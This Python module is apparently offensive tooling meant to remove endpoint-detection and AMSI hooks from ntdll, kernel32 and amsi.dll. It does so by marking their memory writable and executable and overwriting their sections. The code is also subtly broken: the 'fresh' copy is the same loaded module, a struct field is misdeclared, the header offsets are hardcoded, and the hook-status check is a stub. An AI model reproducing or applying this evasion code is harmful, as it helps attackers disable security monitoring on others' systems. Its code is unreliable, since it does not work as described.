"""
API Unhooker — Remove EDR hooks from system DLLs
"""

import ctypes
import ctypes.wintypes
import os
import struct
from typing import Dict, List, Optional, Any, Tuple

import sys
import os as _os
sys.path.append(_os.path.dirname(_os.path.dirname(_os.path.abspath(__file__))))


class APIUnhooker:
    """
    API unhooking techniques
    
    Methods:
    - NTDLL unhooking
    - Kernel32 unhooking
    - AMSI unhooking
    - Native DLL unhooking
    """
    
    @staticmethod
    def unhook_ntdll() -> bool:
        """
        Unhook ntdll.dll by loading fresh copy
        
        Returns:
            True if successful
        """
        try:
            import ctypes
            
            # Get ntdll base address
            ntdll = ctypes.WinDLL('ntdll')
            ntdll_base = ntdll._handle
            
            # Get DOS header
            dos_header = ctypes.cast(ntdll_base, ctypes.POINTER(IMAGE_DOS_HEADER))
            if dos_header.contents.e_magic != 0x5A4D:  # MZ
                return False
            
            # Get NT headers
            nt_headers = ctypes.cast(
                ntdll_base + dos_header.contents.e_lfanew,
                ctypes.POINTER(IMAGE_NT_HEADERS)
            )
            if nt_headers.contents.Signature != 0x4550:  # PE
                return False
            
            # Get .text section
            text_section = None
            sections = ctypes.cast(
                ntdll_base + dos_header.contents.e_lfanew + 24 + 20,
                ctypes.POINTER(IMAGE_SECTION_HEADER)
            )
            
            for i in range(nt_headers.contents.FileHeader.NumberOfSections):
                section_name = struct.unpack("<8s", sections[i].Name)[0].decode('utf-8').strip('\x00')
                if section_name == ".text":
                    text_section = sections[i]
                    break
            
            if text_section is None:
                return False
            
            # Load fresh ntdll
            fresh_ntdll = ctypes.WinDLL('ntdll', handle=None)
            fresh_base = fresh_ntdll._handle
            
            # Get fresh .text section
            fresh_dos = ctypes.cast(fresh_base, ctypes.POINTER(IMAGE_DOS_HEADER))
            fresh_nt = ctypes.cast(
                fresh_base + fresh_dos.contents.e_lfanew,
                ctypes.POINTER(IMAGE_NT_HEADERS)
            )
            fresh_sections = ctypes.cast(
                fresh_base + fresh_dos.contents.e_lfanew + 24 + 20,
                ctypes.POINTER(IMAGE_SECTION_HEADER)
            )
            
            fresh_text = None
            for i in range(fresh_nt.contents.FileHeader.NumberOfSections):
                section_name = struct.unpack("<8s", fresh_sections[i].Name)[0].decode('utf-8').strip('\x00')
                if section_name == ".text":
                    fresh_text = fresh_sections[i]
                    break
            
            if fresh_text is None:
                return False
            
            # Copy fresh .text section
            text_addr = ntdll_base + text_section.VirtualAddress
            text_size = text_section.Misc.VirtualSize
            fresh_text_addr = fresh_base + fresh_text.VirtualAddress
            
            # Change memory protection
            old_protect = ctypes.c_uint32()
            ctypes.windll.kernel32.VirtualProtect(
                text_addr, text_size, 0x40, ctypes.byref(old_protect)
            )
            
            # Copy fresh .text
            ctypes.memmove(text_addr, fresh_text_addr, text_size)
            
            # Restore protection
            ctypes.windll.kernel32.VirtualProtect(
                text_addr, text_size, old_protect, ctypes.byref(old_protect)
            )
            
            return True
        except:
            return False
    
    @staticmethod
    def unhook_kernel32() -> bool:
        """
        Unhook kernel32.dll
        
        Returns:
            True if successful
        """
        try:
            # Similar to ntdll unhooking
            return APIUnhooker.unhook_dll("kernel32")
        except:
            return False
    
    @staticmethod
    def unhook_dll(dll_name: str) -> bool:
        """
        Unhook a specific DLL
        
        Args:
            dll_name: DLL name
            
        Returns:
            True if successful
        """
        try:
            import ctypes
            
            # Get DLL base address
            dll = ctypes.WinDLL(dll_name)
            dll_base = dll._handle
            
            # Load fresh DLL
            fresh_dll = ctypes.WinDLL(dll_name, handle=None)
            fresh_base = fresh_dll._handle
            
            # Get DOS header
            dos_header = ctypes.cast(dll_base, ctypes.POINTER(IMAGE_DOS_HEADER))
            if dos_header.contents.e_magic != 0x5A4D:
                return False
            
            # Get NT headers
            nt_headers = ctypes.cast(
                dll_base + dos_header.contents.e_lfanew,
                ctypes.POINTER(IMAGE_NT_HEADERS)
            )
            
            # Get sections
            sections = ctypes.cast(
                dll_base + dos_header.contents.e_lfanew + 24 + 20,
                ctypes.POINTER(IMAGE_SECTION_HEADER)
            )
            
            # Get fresh sections
            fresh_dos = ctypes.cast(fresh_base, ctypes.POINTER(IMAGE_DOS_HEADER))
            fresh_nt = ctypes.cast(
                fresh_base + fresh_dos.contents.e_lfanew,
                ctypes.POINTER(IMAGE_NT_HEADERS)
            )
            fresh_sections = ctypes.cast(
                fresh_base + fresh_dos.contents.e_lfanew + 24 + 20,
                ctypes.POINTER(IMAGE_SECTION_HEADER)
            )
            
            # Copy all sections
            for i in range(nt_headers.contents.FileHeader.NumberOfSections):
                section = sections[i]
                fresh_section = fresh_sections[i]
                
                if section.Misc.VirtualSize == 0:
                    continue
                
                section_addr = dll_base + section.VirtualAddress
                section_size = section.Misc.VirtualSize
                fresh_section_addr = fresh_base + fresh_section.VirtualAddress
                
                # Change memory protection
                old_protect = ctypes.c_uint32()
                ctypes.windll.kernel32.VirtualProtect(
                    section_addr, section_size, 0x40, ctypes.byref(old_protect)
                )
                
                # Copy fresh section
                ctypes.memmove(section_addr, fresh_section_addr, section_size)
                
                # Restore protection
                ctypes.windll.kernel32.VirtualProtect(
                    section_addr, section_size, old_protect, ctypes.byref(old_protect)
                )
            
            return True
        except:
            return False
    
    @staticmethod
    def unhook_amsi() -> bool:
        """
        Unhook AMSI.dll
        
        Returns:
            True if successful
        """
        return APIUnhooker.unhook_dll("amsi")
    
    @staticmethod
    def unhook_all() -> Dict[str, bool]:
        """
        Unhook all known EDR targets
        
        Returns:
            Dictionary of results
        """
        results = {}
        results["ntdll"] = APIUnhooker.unhook_ntdll()
        results["kernel32"] = APIUnhooker.unhook_kernel32()
        results["amsi"] = APIUnhooker.unhook_amsi()
        return results
    
    @staticmethod
    def get_hook_status() -> Dict[str, bool]:
        """
        Check if DLLs are hooked
        
        Returns:
            Dictionary of hook status
        """
        # Simplified - would compare sections with fresh copies
        return {
            "ntdll": False,
            "kernel32": False,
            "amsi": False
        }


# Windows structs for unhooking
class IMAGE_DOS_HEADER(ctypes.Structure):
    _fields_ = [
        ("e_magic", ctypes.c_uint16),
        ("e_cblp", ctypes.c_uint16),
        ("e_cp", ctypes.c_uint16),
        ("e_crlc", ctypes.c_uint16),
        ("e_cparhdr", ctypes.c_uint16),
        ("e_minalloc", ctypes.c_uint16),
        ("e_maxalloc", ctypes.c_uint16),
        ("e_ss", ctypes.c_uint16),
        ("e_sp", ctypes.c_uint16),
        ("e_csum", ctypes.c_uint16),
        ("e_ip", ctypes.c_uint16),
        ("e_cs", ctypes.c_uint16),
        ("e_lfarlc", ctypes.c_uint16),
        ("e_ovno", ctypes.c_uint16),
        ("e_res", ctypes.c_uint16 * 4),
        ("e_oemid", ctypes.c_uint16),
        ("e_oeminfo", ctypes.c_uint16),
        ("e_res2", ctypes.c_uint16 * 10),
        ("e_lfanew", ctypes.c_int32),
    ]


class IMAGE_FILE_HEADER(ctypes.Structure):
    _fields_ = [
        ("Machine", ctypes.c_uint16),
        ("NumberOfSections", ctypes.c_uint16),
        ("TimeDateStamp", ctypes.c_uint32),
        ("PointerToSymbolTable", ctypes.c_uint32),
        ("NumberOfSymbols", ctypes.c_uint32),
        ("SizeOfOptionalHeader", ctypes.c_uint16),
        ("Characteristics", ctypes.c_uint16),
    ]


class IMAGE_OPTIONAL_HEADER(ctypes.Structure):
    _fields_ = [
        ("Magic", ctypes.c_uint16),
        ("MajorLinkerVersion", ctypes.c_uint8),
        ("MinorLinkerVersion", ctypes.c_uint8),
        ("SizeOfCode", ctypes.c_uint32),
        ("SizeOfInitializedData", ctypes.c_uint32),
        ("SizeOfUninitializedData", ctypes.c_uint32),
        ("AddressOfEntryPoint", ctypes.c_uint32),
        ("BaseOfCode", ctypes.c_uint32),
        ("BaseOfData", ctypes.c_uint32),
        ("ImageBase", ctypes.c_uint32),
        ("SectionAlignment", ctypes.c_uint32),
        ("FileAlignment", ctypes.c_uint32),
        ("MajorOperatingSystemVersion", ctypes.c_uint16),
        ("MinorOperatingSystemVersion", ctypes.c_uint16),
        ("MajorImageVersion", ctypes.c_uint16),
        ("MinorImageVersion", ctypes.c_uint16),
        ("MajorSubsystemVersion", ctypes.c_uint16),
        ("MinorSubsystemVersion", ctypes.c_uint16),
        ("Win32VersionValue", ctypes.c_uint32),
        ("SizeOfImage", ctypes.c_uint32),
        ("SizeOfHeaders", ctypes.c_uint32),
        ("CheckSum", ctypes.c_uint32),
        ("Subsystem", ctypes.c_uint16),
        ("DllCharacteristics", ctypes.c_uint16),
        ("SizeOfStackReserve", ctypes.c_uint32),
        ("SizeOfStackCommit", ctypes.c_uint32),
        ("SizeOfHeapReserve", ctypes.c_uint32),
        ("SizeOfHeapCommit", ctypes.c_uint32),
        ("LoaderFlags", ctypes.c_uint32),
        ("NumberOfRvaAndSizes", ctypes.c_uint32),
    ]


class IMAGE_NT_HEADERS(ctypes.Structure):
    _fields_ = [
        ("Signature", ctypes.c_uint32),
        ("FileHeader", IMAGE_FILE_HEADER),
        ("OptionalHeader", IMAGE_OPTIONAL_HEADER),
    ]


class IMAGE_SECTION_HEADER(ctypes.Structure):
    _fields_ = [
        ("Name", ctypes.c_char * 8),
        ("Misc", ctypes.c_uint32),
        ("VirtualAddress", ctypes.c_uint32),
        ("SizeOfRawData", ctypes.c_uint32),
        ("PointerToRawData", ctypes.c_uint32),
        ("PointerToRelocations", ctypes.c_uint32),
        ("PointerToLinenumbers", ctypes.c_uint32),
        ("NumberOfRelocations", ctypes.c_uint16),
        ("NumberOfLinenumbers", ctypes.c_uint16),
        ("Characteristics", ctypes.c_uint32),
    ]
